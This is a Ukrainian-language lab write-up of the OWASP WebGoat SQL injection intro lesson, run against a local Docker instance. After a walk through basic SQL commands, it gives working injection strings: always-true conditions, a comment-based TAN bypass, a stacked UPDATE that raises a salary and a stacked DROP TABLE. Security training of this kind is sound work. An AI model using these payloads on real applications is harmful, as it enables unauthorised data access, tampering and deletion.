## Мета: A03 Injection

Категорія **A03 — Injection**, урок **SQL Injection (intro)**. Проходимо базу SQL, три класи команд (DML/DDL/DCL).

### Середовище
- **Kali Linux**
- **Docker engine** + контейнер **OWASP WebGoat** (`http://127.0.0.1:8085`)
- Ін'єкція вводиться прямо у форми уроку

### Концепція
SQL-ін'єкція виникає, коли застосунок склеює запит зі свого коду й користувацького вводу без валідації. БД не розрізняє код і дані, тож ввід із SQL-символами (`'`, `--`, `;`) стає частиною запиту й змінює його логіку.

### Основні терміни
* **DML / DDL / DCL** — команди даних (SELECT/UPDATE…) / структури (ALTER/DROP…) / прав (GRANT).
* **String vs Numeric контекст** — значення в лапках (треба закрити `'`) проти значення без лапок.
* **CIA** — Confidentiality / Integrity / Availability.

Працюємо з таблицею `employees`:

![1](images/sql-injection-intro/1.png)

---

### Хід виконання

#### База SQL

**1. SELECT.** Завдання: *retrieve the department of the employee Bob Franco*.
```sql
SELECT department FROM employees WHERE first_name='Bob' AND last_name='Franco'
```

![2](images/sql-injection-intro/2.png)

**2. DML — UPDATE.** Завдання: *change the department of Tobi Barnett to 'Sales'*.
```sql
UPDATE employees SET department='Sales' WHERE first_name='Tobi' AND last_name='Barnett'
```

![3](images/sql-injection-intro/3.png)

**3. DDL — ALTER.** Завдання: *add the column 'phone' (varchar(20)) to the table 'employees'*.
```sql
ALTER TABLE employees ADD phone varchar(20)
```

![4](images/sql-injection-intro/4.png)

**4. DCL — GRANT.** Завдання: *grant rights to the table grant_rights to user unauthorized_user*.
```sql
GRANT ALL PRIVILEGES ON grant_rights TO unauthorized_user
```

![5](images/sql-injection-intro/5.png)

#### Ін'єкція

**5. String injection.** Завдання: *retrieve all the users... You should not need to know any specific user name*. Поле в лапках — закриваємо `'` і дописуємо завжди-істинну умову:
```sql
Smith' or '1'='1
```
Запит стає `... last_name = 'Smith' or '1'='1'` і повертає всіх користувачів.

![6](images/sql-injection-intro/6.png)

**6. Numeric injection.** Поле `User_Id` без лапок — лапка не потрібна:
```sql
1 or '1'='1'
```
`SELECT * FROM user_data WHERE Login_Count=2 and userid= 1 or '1'='1'`

![7](images/sql-injection-intro/7.png)

#### Злам CIA

**7. Confidentiality.** Обхід через поле `Employee Name`, `--` відрізає перевірку TAN:
```sql
wweqwe' or '1'='1' --
```
Бачимо всіх працівників.

![8](images/sql-injection-intro/8.png)

**8. Integrity.** Чейнінг `UPDATE` через `;` у полі `Auth TAN` — піднімаємо собі зарплату:
```sql
3SL99A'; UPDATE employees SET salary='100000' WHERE last_name='Smith' --
```

![9](images/sql-injection-intro/9.png)

**9. Availability.** Завдання: *There seems to be a access_log table... Better go and delete it*. Через `;` дописуємо `DROP TABLE`:
```sql
'; DROP TABLE access_log --
```

![10](images/sql-injection-intro/10.png)

---

Усі 13 сторінок зелені :

![11](images/sql-injection-intro/11.png)

Завдання зроблено, інтро до SQL ін'єкцій пройдено.